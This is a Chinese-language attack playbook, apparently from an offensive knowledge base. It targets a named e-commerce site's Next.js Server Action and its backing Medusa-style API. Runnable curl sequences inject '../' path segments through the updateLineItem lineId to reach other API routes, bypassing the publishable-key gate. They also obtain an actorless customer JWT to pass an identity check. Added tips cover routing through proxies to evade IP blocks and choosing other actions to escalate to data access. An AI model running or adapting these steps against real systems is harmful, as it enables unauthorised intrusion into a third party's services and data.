# Next.js Server Action updateLineItem：lineId 路径注入的「三态分叉」实证与 pk 门绕过

> 本条是 kb#1158 的升级/纠正版。kb#1158 结论为「越界到非 cart 资源时 13 个变体统一塌缩为空车」；本次用 POST 分支 + 不同目标路由打出 84B/102B/123B 三档，证明**越界请求真实执行了目标 handler 的鉴权与 body 校验链**，塌缩只发生在特定 GET-only 路由。

## 适用面 / 前置条件
- Next.js App Router 前端 + 独立 Medusa 风格 API 域（`api.<target>`），BFF 用 Server Action 代理 `/store/*`。
- **零账号**：匿名 `_apg_cart` cookie 即可；BFF 在服务端代持 publishable key，客户端不需要 pk。
- 直连 api 侧 `/store/*` 会被前缀级 pk 门整体拦死（`not_allowed`），必须走 BFF 的 Server Action 通道。
- 执行机裸出口 IP 可能被目标全站 403（548B nginx 页），需经代理出口；`curl` 带 `--noproxy '*'` 视环境而定（本次是「必须走代理出口、但不要再用本机 mitm 改写」）。
- 环境：curl 8.x；4s/请求，零 429。

## 0) 取当轮 Next-Action ID（随构建轮换，勿抄死值）
```bash
T=https://aiprimego.com
curl -sS "$T/cart" -o cart.html
# 从 HTML 引用的 /_next/static/chunks/*.js 里 grep 动作 hash：addToCart / updateLineItem
```
本次取值（仅供对照）：`addToCart=400b462dc0762ad5872119ac0bd7a1b6d370f52317`，`updateLineItem=70585d27d581011ad6360aff2752a47f5783638ad5`。

## 1) 对照基线：api 侧 `/store` 前缀 pk 门
```bash
for R in sellers offers reviews order-groups custom plugin; do
  curl -sk "$T/api" >/dev/null  # 占位
  curl -sk "https://api.aiprimego.com/store/$R?limit=2" -w " [$R %{http_code} %{size_download}B]\n"
done
# 期望：六条全部 200 / 164B
# {"type":"not_allowed","message":"Publishable API key required in the request header: x-publishable-api-key..."}
# 说明：pk 门是 /store 前缀级、先于路由，匿名直连触不到任何 store handler。
```

## 2) 建车，取得真实 cart 与 lineId
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36'
curl -sk -m 30 -A "$UA" -c cookies.txt -D add.hdr -X POST "$T/cart" \
  -H 'Next-Action: <addToCart hash>' -H 'Accept: text/x-component' \
  -H 'Content-Type: text/plain;charset=UTF-8' \
  --data-binary '[{"offerId":"<真实在售 offerId>","quantity":1,"locale":"en"}]' -o add.body
# 判据：200 + Set-Cookie: _apg_cart=cart_...；GET /api/cart/summary → {"count":1,"total":15.99,"currency":"usd"}
```

## 3) 穿越矩阵（主判据：看响应「档位」而不是看状态码）
```bash
POST() { curl -sk -m 30 -A "$UA" -b cookies.txt -X POST "$T/cart" \
  -H 'Next-Action: <updateLineItem hash>' -H 'Accept: text/x-component' \
  -H 'Content-Type: text/plain;charset=UTF-8' --data-binary "$1" -w " [%{http_code} %{size_download}B]\n"; }
POST '["../../../offers",1,"en"]'      # 84B  {"ok":false,"error":"Not Found"}   ← GET-only 路由的 POST
POST '["../../../sellers",1,"en"]'     # 84B
POST '["../../../order-groups",1,"en"]'# 84B
POST '["../../../custom",1,"en"]'      # 84B
POST '["../../../plugin",1,"en"]'      # 84B
POST '["../../../products",1,"en"]'    # 84B
POST '["../../../regions",1,"en"]'     # 84B
POST '["../../../reviews",1,"en"]'     # 102B {"ok":false,"error":"Please sign in to continue."} ← 真挂 POST + authenticate(customer)
POST '["../../../reviews",null,"en"]'  # 84B  ← quantity=null 切 DELETE 分支
POST '["../../../customers",1,"en"]'   # 102B "Please sign in to continue."
```
**判据**：84B 与 102B 两族并存 ⇒ 服务端 dot-segment 归一化真的落到了不同路由/中间件，不是 BFF 统一兜底；且该通道自带 BFF 代持的 publishable key，因此**绕过 /store 前缀 pk 门**。

## 4) 决定性两态：穿 `allowUnregistered` 身份门，抵达 zod
```bash
# 取 actorless customer JWT（actor_id 为空串）
curl -sk -X POST "https://api.aiprimego.com/auth/%63ustomer/emailpass/register" \
  -H 'Content-Type: application/json' \
  --data '{"email":"<随机>@example.com","password":"<随机口令>"}'
# 期望 200 / 423B {"token":"eyJ..."}，payload {"actor_id":"","actor_type":"customer",...}

# 态 A：不带 _apg_jwt
curl -sk -m 30 -A "$UA" -b 'cookies.txt' -X POST "$T/cart" -H 'Next-Action: <updateLineItem hash>' ...
  --data-binary '["../../../customers",1,"en"]'      # 200 / 102B "Please sign in to continue."

# 态 B：Cookie 追加 _apg_jwt=<上一步 JWT>
#   BFF 会把它转成 Authorization: Bearer 转发给 api
#   → POST /store/customers 的 authenticate("customer",{allowUnregistered:true}) 放行
#   → 抵达 StoreCreateCustomer zod
#   期望 200 / 123B {"ok":false,"error":"Invalid request: Unrecognized fields: 'quantity'"}

# 阴性对照：同一 JWT 打 ../../../reviews → 仍 102B（身份门没被"绕过"，只是该路由只 allowUnregistered customers）
```

## 5) 收口核查（决定定级）
```bash
curl -sk -b cookies.txt "$T/api/me"            # {"customer":null}
curl -sk -b cookies.txt "$T/api/cart/summary"  # {"count":1,"total":15.99,"currency":"usd"}
```
无 `cus_` 实体、无 order/inventory 变化 ⇒ medium（路径注入 + 两层门穿透，未产生数据面影响）。

## 为什么止步（源码）
`apps/storefront/src/lib/data/cart.ts:159` `updateLineItem({lineId,quantity})` → `sdk.store.carts.$id.lineItems.$lineId.mutate({$id,$lineId,quantity,...})`；`deleteLineItem` 走 `.delete(qty=null)`。三个位置参数里**只有 lineId 可控且只影响路径**，没有可注入 body 键名的位置 ⇒ body 恒为 `{quantity}`，无法满足 `StoreCreateCustomer` 的字段契约。

## 常见失败原因
| 现象 | 原因 / 处理 |
|---|---|
| 404 / `Server Action not found` | Next-Action 哈希过期，必须从当前构建的 chunk 现取 |
| 所有变体都 84B `Not Found` | 目标路由只挂 GET；换 `reviews` / `customers` 这类真挂 POST 的，或检查是否打到了 `api.` 直连（无 pk） |
| 恒 102B `Please sign in` | 缺 `_apg_jwt`，或 cookie jar 没带上；确认 BFF 只在 `_apg_jwt` 时转 Bearer（客户端自带的 `Authorization`/`x-publishable-api-key` 不转发） |
| 200 但空车 `{"count":0,...}` | 命中了 controller 的特定塌缩分支（GET-only/越界读），这本身也是「路径注入成立、影响受限」的证据，别报未命中 |
| `code=000` / TLS EOF | 代理/出口问题；本目标裸出口 IP 会全站 403，需代理出口 |
| 想升级为数据面 | 唯一剩余障碍是可控 JSON body 键名：去找「自由键 body + 无 Turnstile」的 action 组合（如 updateProfile 类），不要重复在 updateLineItem 上试 |

## 与 kb#1158 的差异（不要混淆）
- kb#1158：只做到 `../complete` 归一化 + 13 个越界变体同形空车 → 结论「统一塌缩」。
- 本条：用 POST 分支打到 `reviews`/`customers`，得到 84B/102B/123B 三档分叉，证明**越界真实执行目标 handler 的鉴权与 body 校验**；并首次证明 `_apg_jwt` → Bearer → `allowUnregistered` 身份门放行 → 抵达 zod。kb#1158 的「统一塌缩」结论应视为局部误判。